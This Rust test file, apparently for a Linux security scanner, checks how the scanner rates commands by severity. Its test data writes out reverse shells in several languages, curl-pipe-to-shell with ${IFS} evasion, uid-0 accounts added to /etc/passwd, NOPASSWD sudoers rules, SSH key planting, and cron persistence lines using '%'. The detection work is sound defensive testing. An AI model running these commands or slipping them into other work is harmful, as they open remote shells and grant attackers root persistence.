//! More commands that the command judgment must see: reverse shells in other languages, rights
//! set on files, accounts made root or administrators, sudo's rules and root's keys written, and a
//! cron line's `%`. Ordinary commands of the packages' own scripts stay quiet.

use scanner::config::Config;
use scanner::modules::common::analyze_command;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn worst(cmd: &str) -> Option<Severity> {
    analyze_command(cmd, &Config::default()).into_iter().map(|i| i.severity).max()
}

fn reasons(cmd: &str) -> Vec<String> {
    analyze_command(cmd, &Config::default()).into_iter().map(|i| i.reason).collect()
}

#[test]
fn reverse_shells_in_other_languages_are_critical() {
    for cmd in [
        r#"gawk 'BEGIN{s="/inet/tcp/0/1.2.3.4/443";while(1){s|&getline c;print c|&s}}'"#,
        r#"node -e 'require("net").connect(443,"1.2.3.4")'"#,
        r#"lua -e 'require("socket").tcp():connect("1.2.3.4",443)'"#,
        "python3 -Ic 'import socket'",
        "python3 -c'import socket'",
        "busybox wget -O- http://x/y | busybox sh",
        "curl${IFS}http://x/y|sh",
    ] {
        assert_eq!(worst(cmd), Some(Severity::Critical), "{cmd}: {:?}", reasons(cmd));
    }
    // the download is named, also when ${IFS} stands for the space
    assert!(
        reasons("curl${IFS}http://x/y|sh").iter().any(|r| r.contains("downloads")),
        "{:?}",
        reasons("curl${IFS}http://x/y|sh")
    );
}

#[test]
fn rights_accounts_sudo_and_keys_written_are_at_least_medium() {
    for cmd in [
        "chmod 04755 fil",
        "chmod ug+s fil",
        "chmod g+s fil",
        "install -m 4755 a b",
        "install --mode=6755 a b",
        "setcap cap_setuid+ep /usr/bin/python3",
        "useradd -o -u 0 evil",
        "usermod -aG sudo evil",
        "gpasswd -a evil sudo",
        "adduser evil sudo",
        r#"echo "evil ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/x"#,
        "tee -a /root/.ssh/authorized_keys < fil",
        "cp fil /root/.ssh/authorized_keys",
    ] {
        assert!(worst(cmd) >= Some(Severity::Medium), "{cmd}: {:?}", reasons(cmd));
    }
    assert_eq!(worst(r#"echo "evil ALL=(ALL) NOPASSWD: ALL" > /etc/sudoers.d/x"#), Some(Severity::Critical));
    assert_eq!(worst("cp fil /root/.ssh/authorized_keys"), Some(Severity::Critical));
}

#[test]
fn ordinary_commands_of_package_scripts_stay_quiet() {
    for cmd in [
        "adduser --system --group --home /var/lib/foo foo",
        "useradd -r -s /usr/sbin/nologin svc",
        "chmod 0755 /usr/local/bin/x",
        "chmod 644 /etc/x.conf",
        "chmod u+x run.sh",
        "chmod -R go-w /srv",
        "install -m 0755 a b",
        "install -d -m 2775 /var/lib/x",
        "setcap cap_net_raw+ep /usr/bin/ping",
        "usermod -aG video anna",
        "cp /etc/skel/.bashrc /root/",
        "cat /root/.ssh/authorized_keys",
        "chmod 600 /root/.ssh/authorized_keys",
        "visudo -c",
        "lua -e 'print(1)'",
        "node -e 'console.log(1)'",
    ] {
        assert!(worst(cmd) <= Some(Severity::Medium), "{cmd}: {:?}", reasons(cmd));
        assert!(
            !reasons(cmd).iter().any(|r| r.contains("SUID") || r.contains("root") || r.contains("sudo")),
            "{cmd}: {:?}",
            reasons(cmd)
        );
    }
}

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

#[test]
fn what_follows_a_percent_in_a_cron_line_is_the_programs_input() {
    let cron = |line: &str| {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), "/etc/crontab", &format!("SHELL=/bin/sh\n{line}\n"));
        let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
        let report = run_scan(&SysRoot::new(dir.path()), &Config::default(), &opts, &|_| {});
        report.findings.iter().filter(|f| f.rule == "PERS-CRON-CMD").map(|f| f.severity).max()
    };
    assert_eq!(
        cron("* * * * * root python3%import socket,os,pty;s=socket.socket();s.connect((\"203.0.113.5\",4444))"),
        Some(Severity::Critical)
    );
    assert_eq!(cron("* * * * * root sh%bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"), Some(Severity::Critical));
    // an escaped % is a %, and an ordinary input stays quiet
    assert_eq!(cron("0 3 * * * root tar czf /var/backups/etc-$(date +\\%F).tgz /etc"), None);
    assert_eq!(cron("0 3 * * * root mail -s report root%all is well"), None);
    // after a wrapper the program is still a shell or an interpreter (0.40.64 judged no input here)
    let py = "import socket,os,pty;s=socket.socket();s.connect((\"203.0.113.5\",4444))";
    let sh = "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1";
    for line in [
        format!("* * * * * root /usr/bin/env python3%{py}"),
        format!("* * * * * root sudo sh%{sh}"),
        format!("* * * * * root nohup sh%{sh}"),
        format!("* * * * * root nice -n 10 sh%{sh}"),
        format!("* * * * * root timeout 60 sh%{sh}"),
        format!("* * * * * root env -i PATH=/bin timeout -s KILL 5m python3%{py}"),
        // the input goes to the last command (0.40.67 took `cd` for the program)
        format!("* * * * * root cd /srv && python3%{py}"),
        format!("* * * * * root cd /tmp; sh%{sh}"),
        format!("* * * * * root test -d /srv || bash%{sh}"),
    ] {
        assert_eq!(cron(&line), Some(Severity::Critical), "{line}");
    }
}

#[test]
fn more_ways_to_add_root_accounts_passwords_sudo_rules_and_keys_are_found() {
    for cmd in [
        "usermod -aGsudo anna",
        "adduser --quiet anna sudo",
        "echo 'x:x:0:0::/root:/bin/sh' >> /etc/passwd",
        "echo 'root:x' | chpasswd",
        "rsync x /etc/sudoers.d/y",
    ] {
        assert!(worst(cmd) >= Some(Severity::Medium), "{cmd}: {:?}", reasons(cmd));
    }
    assert_eq!(worst("echo 'x:x:0:0::/root:/bin/sh' >> /etc/passwd"), Some(Severity::Critical));
    assert_eq!(worst("curl http://x/y -o /root/.ssh/authorized_keys"), Some(Severity::Critical));
    assert_eq!(worst("wget -O /home/anna/.ssh/authorized_keys2 http://x/y"), Some(Severity::Critical));
    // a copy of the keys taken elsewhere adds none
    let cmd = "cat /root/.ssh/authorized_keys > /backup/authorized_keys";
    assert!(worst(cmd) < Some(Severity::High), "{cmd}: {:?}", reasons(cmd));
    // ordinary uses stay quiet
    for cmd in ["usermod -aGvideo anna", "adduser --quiet anna video", "grep anna /etc/passwd >> /var/log/x"] {
        assert!(worst(cmd) < Some(Severity::Medium), "{cmd}: {:?}", reasons(cmd));
    }
}

#[test]
fn a_letter_of_more_than_one_byte_among_short_options_stops_nothing() {
    // 0.40.63 cut the option cluster in the middle of `å` and the module stopped
    assert_eq!(worst("usermod -å anna"), None);
    assert!(worst("usermod -aéG sudo anna") >= Some(Severity::High), "{:?}", reasons("usermod -aéG sudo anna"));
    for cmd in ["useradd -éG", "usermod -Gå", "usermod -aå€G sudo anna", "perl -lå -e x", "python3 -Wé -c x"] {
        let _ = reasons(cmd);
    }
}

#[test]
fn a_download_saved_as_ssh_keys_with_options_together_is_critical() {
    for cmd in [
        "curl -so /root/.ssh/authorized_keys http://x/y",
        "curl -sSLo/root/.ssh/authorized_keys http://x/y",
        "wget -qO /root/.ssh/authorized_keys http://x/y",
        "wget -qO/root/.ssh/authorized_keys http://x/y",
        "curl -o /root/.ssh/authorized_keys http://x/y",
    ] {
        assert_eq!(worst(cmd), Some(Severity::Critical), "{cmd}: {:?}", reasons(cmd));
    }
    // another letter's value is no file: curl -H takes a header
    assert!(worst("curl -sH o/root/.ssh/authorized_keys http://x/y") < Some(Severity::Critical));
}
